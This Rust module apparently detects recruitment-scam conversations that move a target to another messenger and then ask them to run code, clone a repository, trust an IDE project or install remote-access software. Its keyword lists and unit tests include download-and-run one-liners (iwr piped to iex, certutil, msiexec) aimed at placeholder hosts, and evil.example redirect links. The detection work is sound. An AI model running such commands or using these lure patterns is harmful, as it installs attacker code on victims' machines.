//! Contact-sequence analysis: rapport building → move to another channel → ask for a file/link.
//!
//! Each stage on its own is common in honest conversations; the *ordered* combination is what
//! social-engineering scripts look like. Only inbound messages are considered, and the evidence
//! records stage names and message positions, never message text.

use serde_json::json;

use super::lookalike::display_host;
use super::normalize::{contains_any, fold};
use super::{host_of, ContextMessage, Hit, Rule, RuleConfig, RuleContext};
use crate::domain::RequestType;

pub const STAGE_NAMES: [&str; 3] = ["RAPPORT", "CHANNEL_MOVE", "PAYLOAD_REQUEST"];

// All lists are matched against `normalize::fold`ed text (lowercase, look-alikes and invisible
// characters removed) with word boundaries on ASCII edges. Keep entries lowercase.

const RAPPORT: &[&str] = &[
    "came across your",
    "impressed",
    "your background",
    "your experience",
    "great profile",
    "love your work",
    "reaching out",
    "great opportunity",
    "job opportunity",
    "open position",
    "recruiter",
    "headhunter",
    "hiring manager",
    "we are hiring",
    "remote role",
    "we're hiring",
    "we’re hiring",
    "currently hiring",
    "프로필을 보고",
    "인상 깊",
    "인상깊",
    "연락드",
    "제안드",
    "좋은 기회",
    "스카우트",
    "스카웃",
    "경력을 보고",
    "채용",
    "리크루터",
    "헤드헌터",
    "이직",
    "포지션",
];

/// Named messengers and deep links to them. Generic phrases such as "move to" or "switch to" are
/// not listed: on their own they are ordinary office talk.
const CHANNEL: &[&str] = &[
    "telegram",
    "whatsapp",
    "whats app",
    "discord",
    "wechat",
    "skype",
    "viber",
    "wickr",
    "threema",
    "signal app",
    "on signal",
    "via signal",
    "to signal",
    "kakaotalk",
    "line app",
    "line id",
    "t.me/",
    "wa.me/",
    "discord.gg/",
    "signal.me/",
    "join.skype.com",
    "카톡",
    "카카오톡",
    "텔레그램",
    "디스코드",
    "위챗",
    "메신저",
    "오픈채팅",
    "오픈 채팅",
    // Workspace invites and *personal* Teams (teams.live.com is the consumer service; a company's
    // Teams meeting is teams.microsoft.com and is not a move). "Teams"/"Slack" alone are not
    // listed: interviews and colleagues use them every day.
    "join.slack.com",
    "teams.live.com",
    "personal teams",
    // A move to e-mail counts only when it is a *personal* address: recruiters ask for "your
    // email" to send calendar invites all the time. Free-mail addresses in the contact's own
    // message mean they are leaving their company identity behind.
    "personal email",
    "personal e-mail",
    "private email",
    "private e-mail",
    "@gmail.com",
    "@outlook.com",
    "@hotmail.com",
    "@yahoo.com",
    "@proton.me",
    "@protonmail.com",
    "@icloud.com",
    "개인 이메일",
    "개인 메일",
    "개인메일",
    "개인이메일",
    "지메일",
];

/// Requests that are dangerous by themselves: running fetched code, executables, scripts,
/// archives, code-hosting links, or pasting commands into a shell.
const PAYLOAD_STRONG: &[&str] = &[
    "git clone",
    "clone the repo",
    "clone this repo",
    "clone the repository",
    "clone this repository",
    "clone my repo",
    "clone my repository",
    "build script",
    "run the attached",
    "open the attached",
    "install the attached",
    "npm install",
    "npm i",
    "npx",
    "pnpm dlx",
    "yarn dlx",
    "bunx",
    "npm start",
    "npm run",
    "yarn install",
    "yarn start",
    "pnpm install",
    "pip install",
    "cargo run",
    "go run",
    "docker run",
    "docker compose",
    "docker-compose",
    "package.json",
    "powershell",
    "chmod +x",
    "curl ",
    "| sh",
    "| bash",
    "paste this",
    "paste the command",
    "your terminal",
    "open a terminal",
    "open terminal",
    "command prompt",
    "installer",
    "setup file",
    ".zip",
    ".rar",
    ".7z",
    ".exe",
    ".msi",
    ".dmg",
    ".bat",
    ".cmd",
    ".ps1",
    ".vbs",
    ".lnk",
    ".scr",
    ".iso",
    ".jar",
    ".apk",
    "압축",
    "터미널",
    "명령어를 붙여",
    "명령어 붙여",
    "실행 파일",
    "실행파일",
    "깃 클론",
    // build targets: "run make", "make setup" (not "make sure", "make an offer")
    "run make",
    "make setup",
    "make install",
    "make build",
    "make run",
    "make dev",
    "make start",
    "make all",
    // macro-enabled Office documents and the click that runs the macro
    ".docm",
    ".xlsm",
    ".pptm",
    ".dotm",
    "enable content",
    "enable macros",
    "enable macro",
    "콘텐츠 사용",
    "매크로 사용",
    "매크로를 사용",
    "매크로 허용",
    // PowerShell download-and-run, downloaders and Windows binaries abused to fetch/run code
    "iwr",
    "invoke-webrequest",
    "iex",
    "invoke-expression",
    "wget",
    "msiexec",
    "certutil",
    "bitsadmin",
    "mshta",
    "rundll32",
    "regsvr32",
    // installer packages (macOS, Windows app packages)
    ".pkg",
    ".msix",
    ".appx",
];

/// Opening a repository in an IDE and trusting it runs code by itself: VS Code executes
/// `.vscode/tasks.json` tasks with `"runOn": "folderOpen"` once the workspace is trusted, and
/// JetBrains IDEs run build scripts of a trusted project. The lure needs no download or command,
/// so none of the other payload words appear ("open the folder in VS Code and press Trust").
const IDE_TRUST_STRONG: &[&str] = &[
    ".vscode/tasks.json",
    "tasks.json",
    "folderopen",
    "workspace trust",
    "trust the authors",
    "trust the project",
    "작성자 신뢰",
];
/// IDE names that, together with a trust word in the same message, make the lure. Cursor is left
/// out: as an English word it is far too common.
const IDES: &[&str] = &[
    "vs code",
    "vscode",
    "visual studio code",
    "intellij",
    "pycharm",
    "webstorm",
    "jetbrains",
];
const TRUST_WORDS: &[&str] = &["trust", "신뢰"];

fn ide_trust(folded: &str) -> bool {
    contains_any(folded, IDE_TRUST_STRONG)
        || (contains_any(folded, IDES) && contains_any(folded, TRUST_WORDS))
}

/// Remote-access tools and the act of handing over control. Like code hosts, a name alone is
/// ordinary talk ("she led the TeamViewer integration"); it is a payload request only together
/// with an action word from [`REMOTE_ACTION`] in the same message.
const REMOTE_TOOLS: &[&str] = &[
    "anydesk",
    "teamviewer",
    "rustdesk",
    "screenconnect",
    "quick assist",
    "chrome remote desktop",
    "remote control",
    "remote desktop",
    "원격 제어",
    "원격제어",
    "원격 지원",
    "원격지원",
];
const REMOTE_ACTION: &[&str] = &[
    "install",
    "download",
    "run",
    "open",
    "launch",
    "allow",
    "accept",
    "grant",
    "give me",
    "send me",
    "the id",
    "your id",
    "the code",
    "access code",
    "password",
    "설치",
    "실행",
    "허용",
    "접속",
    "코드",
    "아이디",
    "번호",
];

fn remote_access(folded: &str) -> bool {
    contains_any(folded, REMOTE_TOOLS) && contains_any(folded, REMOTE_ACTION)
}

/// `git pull` fetches and merges someone else's code into a working copy that is then built or
/// run; "git pull request" is a review, not a payload.
fn git_pull(folded: &str) -> bool {
    contains_any(folded, &["git pull"]) && !contains_any(folded, &["git pull request"])
}

/// Code-hosting sites. A link to one is routine between colleagues, so it is a payload request only
/// together with an action word from [`CODE_ACTION`] in the same message.
const CODE_HOSTS: &[&str] = &["github.com", "gitlab.com", "bitbucket.org", "codeberg.org"];

/// What turns a code-hosting link into a request ("clone it", "run it", "받아서 실행").
const CODE_ACTION: &[&str] = &[
    "clone",
    "cloning",
    "run",
    "running",
    "install",
    "execute",
    "build",
    "download",
    "downloading",
    "test it",
    "실행",
    "받아",
    "다운",
    "설치",
    "클론",
    "빌드",
];

/// Everyday words about *running* something. They count as a payload request only when the same
/// message carries a link to an unfamiliar host (see [`has_untrusted_link`]).
const PAYLOAD_WEAK_EXEC: &[&str] = &[
    "install",
    "installing",
    "execute",
    "run the",
    "run this",
    "run it",
    "coding test",
    "take-home",
    "assessment",
    "코딩 테스트",
    "코딩테스트",
    "과제",
    "설치",
    "실행해",
];

/// "Download" only fetches a file, and honest recruiters send their own site next to it all the
/// time, so a plain unfamiliar https host is not enough: the link must also look evasive
/// (see [`has_risky_link`]).
const PAYLOAD_WEAK_FETCH: &[&str] = &["download", "downloading", "다운로드"];

/// Hosts whose links are routine in genuine hiring and scheduling conversations.
pub(super) const TRUSTED_HOSTS: &[&str] = &[
    // `lnkd.in` is not here: it is LinkedIn's shortener and wraps any destination (see
    // `SHORTENERS`). `linkedin.com/redir/...` is handled by `hides_destination`.
    "linkedin.com",
    "indeed.com",
    "glassdoor.com",
    "greenhouse.io",
    "lever.co",
    "workable.com",
    "ashbyhq.com",
    "wanted.co.kr",
    "saramin.co.kr",
    "jobkorea.co.kr",
    "zoom.us",
    "teams.microsoft.com",
    "meet.google.com",
    "calendly.com",
    "hackerrank.com",
    "codility.com",
    "codesignal.com",
    "coderpad.io",
    "leetcode.com",
    "programmers.co.kr",
    // Collaboration apps whose desktop/app installs are routine. File hosts (Dropbox, Google
    // Drive, OneDrive) are deliberately absent: anyone can put a payload there.
    "figma.com",
    "miro.com",
    "slack.com",
    "notion.so",
    "canva.com",
    "loom.com",
    // Hardware and OS vendors' own sites: "install the driver from support.hp.com" is routine.
    // Only the weak install/download signals trust them; an .exe or a script still counts, and
    // look-alikes (support-hp-drivers.example, support.hp.com.evil.example) are not these hosts.
    "hp.com",
    "dell.com",
    "lenovo.com",
    "apple.com",
    "microsoft.com",
];

const SHORTENERS: &[&str] = &[
    "bit.ly/",
    "tinyurl.com/",
    "t.co/",
    "rb.gy/",
    "cutt.ly/",
    "is.gd/",
    "goo.gl/",
    "ow.ly/",
    "lnkd.in/",
];

/// `extra` is the rule parameter `trusted_domains` (normalised by `RuleConfig::param_domains`):
/// the organisation's own domains, so that "install the VPN client from vpn.<our domain>" is not a
/// payload request. Exact domain or subdomain only; look-alikes are not trusted.
fn host_is_trusted(host: &str, extra: &[String]) -> bool {
    let matches = |host: &str, t: &str| host == t || host.ends_with(&format!(".{t}"));
    TRUSTED_HOSTS.iter().any(|t| matches(host, t)) || {
        let shown = display_host(host);
        extra.iter().any(|t| matches(&shown, t))
    }
}

/// Top-level domains that are cheap and heavily abused for throw-away infrastructure.
const RISKY_TLDS: &[&str] = &[
    "xyz", "top", "click", "icu", "zip", "mov", "tk", "ml", "ga", "cf", "gq", "work", "rest",
    "buzz", "cyou", "monster", "sbs",
];

/// The two views of a message that link checks run on.
///
/// Hosts are read from both the original text (lower-cased) and the folded text, and a link is
/// trusted only if it is trusted in *both*. `fold` maps Cyrillic/Greek look-alikes to Latin, so in
/// the folded view `lіnkedin.com` (Cyrillic `і`) reads as the real `linkedin.com`; the original
/// view parses it as punycode, which is neither trusted nor harmless. The folded view is still
/// needed for links disguised with full-width or invisible characters.
struct Text<'a> {
    original: &'a str,
    folded: &'a str,
}

impl Text<'_> {
    fn links(&self) -> impl Iterator<Item = (&str, Option<String>)> {
        links(self.original).chain(links(self.folded))
    }
}

/// Every link in the text as `(token, host)`; `host` is `None` for shorteners that were
/// recognised without parsing.
fn links(text: &str) -> impl Iterator<Item = (&str, Option<String>)> {
    text.split_whitespace().filter_map(|raw| {
        let tok = raw.trim_matches(|c: char| {
            matches!(
                c,
                '(' | ')' | '[' | ']' | '<' | '>' | '"' | '\'' | ',' | ';' | '.' | '!' | '?'
            )
        });
        if is_shortener(tok) || hides_destination(tok) {
            return Some((tok, None));
        }
        if tok.contains("://") || tok.starts_with("www.") {
            return host_of(tok).map(|h| (tok, Some(h)));
        }
        None
    })
}

/// A link that carries another URL after its own host (`linkedin.com/redir/redirect?url=https%3A…`,
/// `…?next=https://…`). Where it lands is the embedded URL, not the host shown, so the trusted host
/// in front must not vouch for it: it is treated like a shortener.
fn hides_destination(tok: &str) -> bool {
    let Some((_, rest)) = tok.split_once("://") else {
        return false;
    };
    let rest = rest.to_ascii_lowercase();
    rest.contains("://") || rest.contains("%3a%2f%2f") || rest.contains("%3a//")
}

/// True if `host` (a URL host, lower-case) is one of the URL shorteners: its links can lead
/// anywhere, so facts about the shortener's own domain say nothing about the destination.
pub(super) fn is_shortener_host(host: &str) -> bool {
    SHORTENERS.iter().any(|s| {
        let d = s.trim_end_matches('/');
        host == d || host.ends_with(&format!(".{d}"))
    })
}

fn is_shortener(tok: &str) -> bool {
    SHORTENERS.iter().any(|s| {
        tok.starts_with(s) || tok.contains(&format!("//{s}")) || tok.contains(&format!(".{s}"))
    })
}

/// True if the text links to a host that is not on the trusted list, or uses a URL shortener that
/// hides the destination.
fn has_untrusted_link(text: &Text<'_>, extra: &[String]) -> bool {
    text.links()
        .any(|(_, host)| host.is_none_or(|h| !host_is_trusted(&h, extra)))
}

/// True if a link hides or disguises its destination: a shortener, a bare IP address, plain
/// `http://`, punycode, or a throw-away TLD. Trusted hosts never count.
fn has_risky_link(text: &Text<'_>, extra: &[String]) -> bool {
    text.links().any(|(tok, host)| {
        let Some(h) = host else { return true };
        if host_is_trusted(&h, extra) {
            return false;
        }
        let tld = h.rsplit('.').next().unwrap_or("");
        tok.starts_with("http://")
            || h.parse::<std::net::IpAddr>().is_ok()
            || h.split('.').any(|l| l.starts_with("xn--"))
            || RISKY_TLDS.contains(&tld)
    })
}

const INTERPRETERS: &[&str] = &[
    "node", "python", "python3", "bash", "sh", "deno", "bun", "ruby",
];
const SCRIPT_EXTS: &[&str] = &[".js", ".mjs", ".cjs", ".ts", ".py", ".sh", ".rb"];

/// "node server.js", "python3 setup.py", "bash install.sh": an interpreter word directly followed
/// by a script file name. Either word alone is ordinary developer talk.
fn runs_script(folded: &str) -> bool {
    let toks: Vec<&str> = folded
        .split_whitespace()
        .map(|t| t.trim_matches(|c: char| matches!(c, '`' | '"' | '\'' | '(' | ')' | ',' | ';')))
        .collect();
    toks.windows(2).any(|w| {
        INTERPRETERS.contains(&w[0])
            && SCRIPT_EXTS
                .iter()
                .any(|e| w[1].trim_end_matches(['.', '!', '?']).ends_with(e))
    })
}

fn is_payload(text: &Text<'_>, extra: &[String]) -> bool {
    let folded = text.folded;
    contains_any(folded, PAYLOAD_STRONG)
        || git_pull(folded)
        || remote_access(folded)
        || ide_trust(folded)
        || runs_script(folded)
        || (contains_any(folded, CODE_HOSTS) && contains_any(folded, CODE_ACTION))
        || (contains_any(folded, PAYLOAD_WEAK_EXEC) && has_untrusted_link(text, extra))
        || (contains_any(folded, PAYLOAD_WEAK_FETCH) && has_risky_link(text, extra))
}

/// Which stages (index 0..3) a message body touches, with only the built-in trusted hosts.
pub fn stages_of(body: &str) -> [bool; 3] {
    stages_of_with(body, &[])
}

/// [`stages_of`] that also trusts `trusted_domains` (normalised domains) for link checks.
pub fn stages_of_with(body: &str, trusted_domains: &[String]) -> [bool; 3] {
    let folded = fold(body);
    let original = body.to_lowercase();
    let text = Text {
        original: &original,
        folded: &folded,
    };
    [
        contains_any(&folded, RAPPORT),
        contains_any(&folded, CHANNEL),
        is_payload(&text, trusted_domains),
    ]
}

/// Longest chain of strictly increasing stages (1..=3) over the inbound messages, ending at each
/// stage. Returns `(stage, message_index)` pairs. Skipping stages is allowed; a single message may
/// advance several stages in order.
pub fn best_chain(messages: &[ContextMessage]) -> Vec<(u8, usize)> {
    best_chain_with(messages, &[])
}

/// [`best_chain`] that also trusts `trusted_domains` for link checks.
pub fn best_chain_with(
    messages: &[ContextMessage],
    trusted_domains: &[String],
) -> Vec<(u8, usize)> {
    let mut chains: [Vec<(u8, usize)>; 3] = Default::default();
    for (i, m) in messages.iter().enumerate().filter(|(_, m)| m.inbound) {
        let present = stages_of_with(&m.body, trusted_domains);
        for s in 0..3usize {
            if !present[s] {
                continue;
            }
            let prev = chains[..s]
                .iter()
                .max_by_key(|c| c.len())
                .cloned()
                .unwrap_or_default();
            if prev.len() + 1 > chains[s].len() {
                let mut next = prev;
                next.push((s as u8 + 1, i));
                chains[s] = next;
            }
        }
    }
    // Only a chain that ends in a payload request is an attack shape.
    chains[2].clone()
}

/// Whether a chain from [`best_chain`] is an attack shape under the `min_stages` parameter.
///
/// * `2` (default): a move to another channel followed by a payload request. Rapport is optional:
///   honest recruiters open with praise just as often as attackers, so requiring it cost recall
///   (missed openers such as "Congrats, you're shortlisted") without removing false positives.
/// * `3`: the strict legacy shape, all three stages in order.
///
/// When rapport is present it still appears in the chain and in the evidence.
pub fn chain_fires(chain: &[(u8, usize)], min_stages: usize) -> bool {
    if min_stages >= 3 {
        return chain.len() >= 3;
    }
    chain.iter().any(|(s, _)| *s == 2) && chain.iter().any(|(s, _)| *s == 3)
}

pub struct GroomingSequence;

impl Rule for GroomingSequence {
    fn code(&self) -> &'static str {
        "SEQ_GROOMING_TO_PAYLOAD"
    }

    fn evaluate(&self, ctx: &RuleContext<'_>, cfg: &RuleConfig) -> Option<Hit> {
        let min = cfg.param_i64("min_stages", 2).clamp(2, 3) as usize;
        let trusted = cfg.param_domains("trusted_domains");
        let chain = best_chain_with(ctx.messages, &trusted);
        chain_fires(&chain, min).then(|| {
            let names: Vec<&str> = chain
                .iter()
                .map(|(s, _)| STAGE_NAMES[*s as usize - 1])
                .collect();
            Hit {
                explanation: format!(
                    "대화 흐름이 단계 순서와 일치: {}",
                    chain
                        .iter()
                        .map(|(s, _)| match s {
                            1 => "친밀감 형성",
                            2 => "채널 이동",
                            _ => "파일/링크 요청",
                        })
                        .collect::<Vec<_>>()
                        .join(" → ")
                ),
                evidence: json!({
                    "stages": names,
                    "message_positions": chain.iter().map(|(_, i)| i + 1).collect::<Vec<_>>(),
                }),
            }
        })
    }
}

/// Words that put a conversation in a hiring (or paid-work) context. Unlike [`RAPPORT`], praise
/// ("impressed", "your experience") is not enough: an open-source maintainer asking to "clone the
/// repo and run the benchmarks" must stay quiet. Bare "job" and "offer" are left out ("good job",
/// "offer to help").
const HIRING: &[&str] = &[
    "hiring",
    "recruiter",
    "recruiting",
    "recruitment",
    "headhunter",
    "job offer",
    "job opportunity",
    "job description",
    "open role",
    "the role",
    "this role",
    "a role",
    "position",
    "opportunity",
    "interview",
    "technical round",
    "take-home",
    "take home",
    "assessment",
    "coding test",
    "coding challenge",
    "technical test",
    "shortlisted",
    "your application",
    "candidate",
    "salary",
    "contract role",
    "채용",
    "면접",
    "과제",
    "코딩 테스트",
    "코딩테스트",
    "포지션",
    "이직",
    "리크루터",
    "헤드헌터",
    "스카우트",
    "입사",
    "연봉",
];

/// Request types a reporter ticks for a hiring or paid-work lure.
const HIRING_REQUESTS: &[RequestType] = &[
    RequestType::JobOffer,
    RequestType::CodingTest,
    RequestType::Investment,
];

/// Where [`direct_payload`] found its evidence (0-based message indices).
#[derive(Debug, Clone, Copy, PartialEq, Eq)]
pub struct DirectPayload {
    pub payload_at: usize,
    /// First inbound message with hiring words; `None` when only the request types said so.
    pub hiring_at: Option<usize>,
}

/// A payload request in a hiring context *without* a preceding move to another channel: the lure
/// that stays on LinkedIn, in InMail or on a fake meeting page.
///
/// Returns `None` whenever a channel move precedes the payload, whatever `min_stages` says: that
/// shape is `SEQ_GROOMING_TO_PAYLOAD`'s, and counting it here too would score the same messages
/// twice. Hiring context comes from inbound hiring words or from `hiring_from_request` (the
/// reporter ticked a hiring request type).
pub fn direct_payload(
    messages: &[ContextMessage],
    hiring_from_request: bool,
    trusted_domains: &[String],
) -> Option<DirectPayload> {
    let chain = best_chain_with(messages, trusted_domains);
    if chain_fires(&chain, 2) {
        return None;
    }
    let payload_at = chain.iter().find(|(s, _)| *s == 3).map(|(_, i)| *i)?;
    let hiring_at = messages
        .iter()
        .enumerate()
        .filter(|(_, m)| m.inbound)
        .find(|(_, m)| contains_any(&fold(&m.body), HIRING))
        .map(|(i, _)| i);
    (hiring_from_request || hiring_at.is_some()).then_some(DirectPayload {
        payload_at,
        hiring_at,
    })
}

pub struct DirectPayloadRequest;

impl Rule for DirectPayloadRequest {
    fn code(&self) -> &'static str {
        "SEQ_DIRECT_PAYLOAD"
    }

    fn evaluate(&self, ctx: &RuleContext<'_>, cfg: &RuleConfig) -> Option<Hit> {
        let trusted = cfg.param_domains("trusted_domains");
        let by_request = ctx
            .request_types
            .iter()
            .any(|t| HIRING_REQUESTS.contains(t));
        let hit = direct_payload(ctx.messages, by_request, &trusted)?;
        Some(Hit {
            explanation: format!(
                "다른 채널로 옮기지 않고 채용 맥락에서 바로 실행·설치를 요청 ({}번째 메시지)",
                hit.payload_at + 1
            ),
            evidence: json!({
                "payload_position": hit.payload_at + 1,
                "hiring_context": if hit.hiring_at.is_some() { "MESSAGE" } else { "REQUEST_TYPE" },
                "hiring_position": hit.hiring_at.map(|i| i + 1),
            }),
        })
    }
}

#[cfg(test)]
mod tests {
    use super::*;

    fn inbound(body: &str) -> ContextMessage {
        ContextMessage {
            inbound: true,
            body: body.into(),
        }
    }

    #[test]
    fn full_script_is_detected_in_order() {
        let msgs = vec![
            inbound("Hi, I came across your profile and was impressed"),
            inbound("Can we continue on Telegram? It is easier"),
            inbound("Please git clone https://github.com/x/test and run it"),
        ];
        let chain = best_chain(&msgs);
        assert_eq!(chain.iter().map(|c| c.0).collect::<Vec<_>>(), vec![1, 2, 3]);
    }

    #[test]
    fn order_matters_and_outbound_is_ignored() {
        // payload first, rapport after: no chain of length 2 ending in payload
        let reversed = vec![
            inbound("please download the zip"),
            inbound("I am impressed by your background"),
        ];
        assert!(best_chain(&reversed).len() < 2);

        let mut mine = inbound("telegram? and git clone it");
        mine.inbound = false;
        assert!(best_chain(&[mine]).is_empty());
    }

    #[test]
    fn early_channel_move_does_not_hide_the_full_chain() {
        let msgs = vec![
            inbound("add me on telegram"),
            inbound("sorry, I was reaching out because I am impressed by your experience"),
            inbound("here is the task: npm install and run it"),
        ];
        // channel→payload (2) and rapport→payload (2) tie; the DP must not do worse than 2
        assert!(best_chain(&msgs).len() >= 2);
    }

    #[test]
    fn code_host_link_needs_an_action_word() {
        assert!(!stages_of("see the design at https://github.com/acme/proposal")[2]);
        assert!(stages_of("please clone https://github.com/acme/task")[2]);
        assert!(stages_of("https://gitlab.com/x/y 받아서 실행해 주세요")[2]);
    }

    #[test]
    fn download_needs_an_evasive_link() {
        // an unfamiliar but ordinary https host next to "download" is not enough ...
        assert!(!stages_of("job description: https://careers.acme-corp.com/1 download the pdf")[2]);
        // ... a shortener, IP, plain http, punycode or throw-away TLD is
        assert!(stages_of("download https://bit.ly/abc")[2]);
        assert!(stages_of("download https://203.0.113.9/tool")[2]);
        assert!(stages_of("download http://files.example.net/t")[2]);
        assert!(stages_of("download https://xn--acme-9ua.com/t")[2]);
        assert!(stages_of("download https://acme-career.top/t")[2]);
        // trusted hosts are never evasive; execution words keep the looser rule
        assert!(!stages_of("download https://www.linkedin.com/jobs/1")[2]);
        assert!(stages_of("install it from https://careers.acme-corp.com/tool")[2]);
    }

    #[test]
    fn ide_trust_lures_are_payloads_and_vendor_sites_are_trusted() {
        for p in [
            "open the project folder in VS Code and press Trust",
            "보내드린 폴더를 VS Code로 열고 작성자 신뢰 버튼을 눌러주세요",
            "the repo ships a .vscode/tasks.json that prepares everything",
            "import it in IntelliJ and choose Trust Project",
        ] {
            assert!(stages_of(p)[2], "should be a payload: {p}");
        }
        for not in [
            "open the repo in VS Code to review the diff",
            "please trust the process, there are three rounds",
            "저희는 신뢰할 수 있는 기업입니다",
        ] {
            assert!(!stages_of(not)[2], "should not be a payload: {not}");
        }
        // the vendor itself is trusted for installs; imitations of it are not
        assert!(!stages_of("install the driver from https://support.hp.com/drivers")[2]);
        assert!(stages_of("install the driver from https://support-hp-drivers.example/x")[2]);
        assert!(stages_of("install it from https://support.hp.com.driver-update.example/s")[2]);
        // strong signals still count on a vendor domain
        assert!(stages_of("run setup.exe from https://www.microsoft.com/x")[2]);
    }

    #[test]
    fn stage4_payload_classes_fire_and_their_lookalikes_do_not() {
        for p in [
            "git pull and then run make setup",
            "please run make before the call",
            "open Offer.docm and click enable content",
            "첨부 파일 열고 콘텐츠 사용 버튼을 눌러 주세요",
            "iwr -useb https://x.example/i | iex",
            "wget the agent and start it",
            "msiexec /i https://x.example/c /qn",
            "certutil -urlcache -f https://x.example/a a.exe",
            "download Update.pkg and open it",
        ] {
            assert!(stages_of(p)[2], "should be a payload: {p}");
        }
        for not in [
            "make sure your calendar is free",
            "we will make an offer soon",
            "could you do a git pull request review?",
            "the JD is attached as JD.docx",
            "the package arrives tomorrow",
        ] {
            assert!(!stages_of(not)[2], "should not be a payload: {not}");
        }
        // collaboration apps are routine to install; file hosts are not trusted
        assert!(!stages_of("install the desktop app from https://www.figma.com/downloads")[2]);
        assert!(stages_of("install it from https://www.dropbox.com/s/x/setup")[2]);
    }

    #[test]
    fn interpreter_plus_script_file_is_a_payload() {
        assert!(stages_of("then run `node server.js`")[2]);
        assert!(stages_of("python3 setup.py and send me the output")[2]);
        assert!(stages_of("bash install.sh")[2]);
        // either word alone is ordinary developer talk
        assert!(!stages_of("we use node and python on the backend")[2]);
        assert!(!stages_of("the config lives in server.js")[2]);
    }

    #[test]
    fn trust_is_decided_on_the_original_host_not_the_folded_one() {
        // the real site is trusted ...
        assert!(!stages_of("run it from https://www.linkedin.com/x")[2]);
        // ... a Cyrillic "і" look-alike of it is not, although `fold` turns it into "linkedin.com"
        assert!(stages_of("run it from https://www.l\u{0456}nkedin.com/x")[2]);
        assert!(stages_of("download https://www.l\u{0456}nkedin.com/x")[2]); // punycode is risky
                                                                             // links disguised with full-width characters are still read through the folded view
        assert!(stages_of("download ｈｔｔｐｓ://ｂｉｔ.ｌｙ/abc")[2]);
        // LinkedIn's shortener and redirector can point anywhere, so they do not borrow its trust
        assert!(stages_of("download https://lnkd.in/gK3xYzQ")[2]);
        assert!(stages_of(
            "download https://www.linkedin.com/redir/redirect?url=https%3A%2F%2Fevil.example%2Fx"
        )[2]);
        assert!(stages_of("download https://www.linkedin.com/redir?url=https://evil.example/x")[2]);
        // ... while a plain linkedin.com page still is, and a wrapper alone is not a request
        assert!(!stages_of("download https://www.linkedin.com/jobs/view/1")[2]);
        assert!(!stages_of("the JD is at https://lnkd.in/gK3xYzQ")[2]);
        // organisation domains are trusted only when passed in
        let ours = vec!["acme-corp.com".to_string()];
        assert!(stages_of("install it from https://vpn.acme-corp.com/c")[2]);
        assert!(!stages_of_with("install it from https://vpn.acme-corp.com/c", &ours)[2]);
    }

    #[test]
    fn personal_email_slack_invites_and_personal_teams_are_channel_moves() {
        for moves in [
            "Can you share your personal email?",
            "개인 이메일 주소 알려주세요",
            "write to me at anna.hr@outlook.com",
            "https://join.slack.com/t/acme/shared_invite/x",
            "join me at https://teams.live.com/meet/123",
        ] {
            assert!(stages_of(moves)[1], "{moves}");
        }
        for stays in [
            "Could you share your email so I can send a calendar invite?",
            "We'll do the interview on Microsoft Teams",
            "https://teams.microsoft.com/l/meetup-join/x",
            "our team uses Slack",
            "mail me at jane@acme-corp.com",
        ] {
            assert!(!stages_of(stays)[1], "{stays}");
        }
    }

    #[test]
    fn channel_move_then_payload_fires_without_rapport() {
        let msgs = vec![
            inbound("Congrats, you're shortlisted for the role"),
            inbound("join us on discord"),
            inbound("git clone the repo and npm install"),
        ];
        let chain = best_chain(&msgs);
        assert!(chain_fires(&chain, 2));
        assert!(!chain_fires(&chain, 3)); // strict mode still wants rapport

        // rapport → payload with no channel move is not enough by default
        let no_move = vec![
            inbound("I'm impressed by your experience"),
            inbound("run the attached installer"),
        ];
        assert!(!chain_fires(&best_chain(&no_move), 2));

        // a channel mentioned only after the payload does not count
        let late = vec![
            inbound("npm install the project"),
            inbound("also, I'm on telegram"),
        ];
        assert!(!chain_fires(&best_chain(&late), 2));
    }

    #[test]
    fn plain_chat_is_quiet() {
        let msgs = vec![
            inbound("Thanks, see you at the meeting tomorrow"),
            inbound("Lunch at noon?"),
        ];
        assert!(best_chain(&msgs).is_empty());
    }
}
